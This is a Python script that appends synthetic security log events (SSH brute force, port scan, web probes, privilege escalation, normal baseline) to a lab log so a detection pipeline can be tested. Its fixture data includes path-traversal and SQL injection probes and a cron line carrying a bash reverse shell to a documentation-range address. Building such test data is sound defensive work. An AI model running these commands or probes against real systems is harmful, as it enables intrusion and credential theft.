#!/usr/bin/env python3
"""Write synthetic security events to the lab log stream (§26).

The lab stream exists so the whole pipeline can be demonstrated end to end
without generating real attack traffic against a real host. Events are written
to ``/var/log/ai-shield-lab/events.log``, which is the path
``observability/alloy/config.alloy`` tails as the ``lab`` source.

What this script is NOT:

* It is not an attack tool. It writes lines to a file. It opens no socket,
  scans no port, and authenticates nowhere.
* It is not evidence of detection performance. Events it produces are
  synthetic and trivially separable from real traffic, so any accuracy number
  derived from them would be meaningless. It is a plumbing test: if the
  detector sees nothing, the problem is the pipeline, not the model.

Usage::

    python scripts/generate_lab_events.py --scenario ssh-bruteforce
    python scripts/generate_lab_events.py --scenario ssh-bruteforce --count 200
    python scripts/generate_lab_events.py --scenario normal --rate 20 --duration 60
    python scripts/generate_lab_events.py --list
"""

from __future__ import annotations

import argparse
import json
import random
import sys
import time
from collections.abc import Callable
from dataclasses import asdict, dataclass, field
from datetime import UTC, datetime
from pathlib import Path

DEFAULT_LAB_LOG = Path("/var/log/ai-shield-lab/events.log")

# RFC1918 and documentation ranges only. A synthetic event should never
# contain an address that could plausibly be a real victim's, because these
# logs get quoted in a report.
LAB_NETWORK = "198.51.100.0/24"  # TEST-NET-2, RFC 5737
PUBLIC_IPS = [f"198.51.100.{n}" for n in range(10, 40)]
ADMIN_USER = "lab-admin"
VALID_USER = "lab-operator"


@dataclass
class LabEvent:
    """One synthetic log record, shaped like a parsed syslog line."""

    timestamp: str
    source: str
    host: str
    event_type: str
    severity: str
    user: str | None = None
    src_ip: str | None = None
    dst_port: int | None = None
    method: str | None = None
    path: str | None = None
    status: int | None = None
    message: str = ""
    lab: bool = field(default=True)

    def to_line(self) -> str:
        """Serialise to the newline-delimited JSON the parser consumes."""
        return json.dumps(asdict(self), separators=(",", ":"))


def _now() -> str:
    return datetime.now(UTC).isoformat(timespec="milliseconds")


def _syslog(user: str, src_ip: str, rng: random.Random) -> str:
    """Render a line shaped like the real sshd failure message."""
    prefix = "invalid user " if user.startswith("!") else ""
    return (
        f"Failed password for {prefix}{user.lstrip('!')} from {src_ip} "
        f"port {rng.randint(1024, 65535)} ssh2"
    )


def scenario_ssh_bruteforce(rng: random.Random) -> list[LabEvent]:
    """Distributed password guessing against sshd from a rotating IP pool."""
    events: list[LabEvent] = []
    users = [ADMIN_USER, "root", "test", "ubuntu", "!nonexistent"]
    for _ in range(rng.randint(20, 60)):
        user = rng.choice(users)
        src_ip = rng.choice(PUBLIC_IPS)
        accepted = rng.random() < 0.02
        if accepted:
            message = (
                f"Accepted password for {user} from {src_ip} port {rng.randint(1024, 65535)} ssh2"
            )
            severity, event_type = "notice", "ssh_login_success"
        else:
            message = _syslog(user, src_ip, rng)
            severity, event_type = "warning", "ssh_auth_failure"
        events.append(
            LabEvent(
                timestamp=_now(),
                source="sshd",
                host="lab-host",
                event_type=event_type,
                severity=severity,
                user=user,
                src_ip=src_ip,
                message=message,
            )
        )
    return events


def scenario_port_scan(rng: random.Random) -> list[LabEvent]:
    """A sequential sweep of common ports from one host."""
    src_ip = rng.choice(PUBLIC_IPS)
    events: list[LabEvent] = []
    for port in sorted(rng.sample(range(1, 1025), rng.randint(30, 120))):
        events.append(
            LabEvent(
                timestamp=_now(),
                source="kernel",
                host="lab-host",
                event_type="connection_refused",
                severity="info",
                src_ip=src_ip,
                dst_port=port,
                message=(
                    f"IN=eth0 OUT= SRC={src_ip} DST=198.51.100.1 "
                    f"PROTO=TCP SPT={rng.randint(32768, 60999)} "
                    f"DPT={port} SYN"
                ),
            )
        )
    return events


def scenario_web_probe(rng: random.Random) -> list[LabEvent]:
    """Traversal and injection probes against the web server access log."""
    payloads = [
        "/../../../../etc/passwd",
        "/index.php?file=../../../../etc/shadow",
        "/?q=' OR '1'='1",
        "/.env",
        "/wp-admin/login.php",
        "/cgi-bin/../../bin/sh",
    ]
    events: list[LabEvent] = []
    for _ in range(rng.randint(10, 40)):
        path = rng.choice(payloads)
        events.append(
            LabEvent(
                timestamp=_now(),
                source="nginx",
                host="lab-host",
                event_type="http_request",
                severity="warning",
                src_ip=rng.choice(PUBLIC_IPS),
                method=rng.choice(["GET", "GET", "GET", "POST"]),
                path=path,
                status=rng.choice([400, 403, 404, 500]),
                message=(
                    f'{rng.choice(["GET", "POST"])} {path} HTTP/1.1" '
                    f"{rng.choice([400, 403, 404, 500])} "
                    f"{rng.randint(100, 4000)}"
                ),
            )
        )
    return events


def scenario_privilege_escalation(rng: random.Random) -> list[LabEvent]:
    """sudo abuse and a suspicious cron install after a low-priv login."""
    events = [
        LabEvent(
            timestamp=_now(),
            source="sudo",
            host="lab-host",
            event_type="sudo_command",
            severity="notice",
            user=VALID_USER,
            src_ip=rng.choice(PUBLIC_IPS),
            message=f"{VALID_USER} : TTY=pts/0 ; PWD=/home/lab ; USER=root ; COMMAND=/bin/bash",
        )
    ]
    events.append(
        LabEvent(
            timestamp=_now(),
            source="cron",
            host="lab-host",
            event_type="cron_installed",
            severity="warning",
            user="root",
            message="(root) CMD (/bin/bash -i >& /dev/tcp/198.51.100.77/4444 0>&1)",
        )
    )
    return events


def scenario_normal(rng: random.Random) -> list[LabEvent]:
    """Baseline traffic. This is the negative class, and it is required.

    A detector evaluated only against attack traffic learns to say yes to
    everything. Any future measurement has to include a normal baseline or the
    false-positive rate is unmeasurable.
    """
    events: list[LabEvent] = []
    for _ in range(rng.randint(20, 50)):
        user = rng.choice([VALID_USER, ADMIN_USER, "deploy"])
        events.append(
            LabEvent(
                timestamp=_now(),
                source="sshd",
                host="lab-host",
                event_type="ssh_login_success",
                severity="notice",
                user=user,
                src_ip=rng.choice(PUBLIC_IPS),
                message=(
                    f"Accepted publickey for {user} from {rng.choice(PUBLIC_IPS)} "
                    f"port {rng.randint(1024, 65535)} ssh2"
                ),
            )
        )
    for _ in range(rng.randint(20, 60)):
        events.append(
            LabEvent(
                timestamp=_now(),
                source="nginx",
                host="lab-host",
                event_type="http_request",
                severity="info",
                src_ip=rng.choice(PUBLIC_IPS),
                method=rng.choice(["GET", "GET", "GET", "POST"]),
                path=rng.choice(
                    ["/", "/health", "/api/v1/stats", "/login", "/assets/app.js", "/docs"]
                ),
                status=rng.choice([200, 200, 200, 200, 201, 304, 404]),
                message='GET / HTTP/1.1" 200 1204',
            )
        )
    return events


SCENARIOS: dict[str, Callable[[random.Random], list[LabEvent]]] = {
    "ssh-bruteforce": scenario_ssh_bruteforce,
    "port-scan": scenario_port_scan,
    "web-probe": scenario_web_probe,
    "privilege-escalation": scenario_privilege_escalation,
    "normal": scenario_normal,
}


def write_events(events: list[LabEvent], destination: Path) -> int:
    """Append to the lab log. The file is opened in append mode on purpose.

    Truncating would destroy the window a detector is currently working on:
    the lab log is the same stream, not a per-run fixture.
    """
    destination.parent.mkdir(parents=True, exist_ok=True)
    with destination.open("a", encoding="utf-8") as handle:
        for event in events:
            handle.write(event.to_line() + "\n")
    return len(events)


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter
    )
    parser.add_argument(
        "--scenario",
        choices=sorted(SCENARIOS),
        help="which event pattern to emit",
    )
    parser.add_argument(
        "--count",
        type=int,
        default=1,
        help="repeat the scenario N times (default: 1)",
    )
    parser.add_argument(
        "--rate",
        type=float,
        default=0.0,
        help="seconds between scenario repetitions; 0 means as fast as possible",
    )
    parser.add_argument(
        "--duration",
        type=float,
        default=0.0,
        help="run continuously for N seconds, ignoring --count (0 = no)",
    )
    parser.add_argument(
        "--seed",
        type=int,
        default=None,
        help="RNG seed; the same seed produces the same events",
    )
    parser.add_argument(
        "--output",
        type=Path,
        default=DEFAULT_LAB_LOG,
        help=f"lab log path (default: {DEFAULT_LAB_LOG})",
    )
    parser.add_argument("--list", action="store_true", help="list scenarios and exit")
    args = parser.parse_args(argv)

    if args.list:
        print("scenarios:")
        for name, fn in sorted(SCENARIOS.items()):
            summary = (fn.__doc__ or "").strip().splitlines()[0]
            print(f"  {name:<22} {summary}")
        return 0

    if not args.scenario:
        parser.error("--scenario is required (or use --list)")

    # S311: `random` is correct here and `secrets` would be wrong. This
    # generates synthetic demo data whose only requirement is reproducible
    # from --seed. A cryptographic RNG would add nothing but slower, less
    # reproducible output.
    rng = random.Random(args.seed)  # noqa: S311
    total = 0
    deadline = time.monotonic() + args.duration if args.duration > 0 else None

    try:
        while True:
            for _ in range(max(1, args.count)):
                total += write_events(SCENARIOS[args.scenario](rng), args.output)
            if args.rate > 0:
                time.sleep(args.rate)
            if deadline is not None:
                if time.monotonic() >= deadline:
                    break
            elif args.duration == 0:
                break
    except KeyboardInterrupt:
        pass
    except PermissionError as exc:
        print(f"cannot write {args.output}: {exc}", file=sys.stderr)
        print(
            "The lab path is normally written from inside the Alloy container, "
            "where it is a bind mount. On the host, create it first:\n"
            "  sudo mkdir -p /var/log/ai-shield-lab && sudo chown $USER /var/log/ai-shield-lab",
            file=sys.stderr,
        )
        return 1

    print(f"wrote {total} lab events to {args.output}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
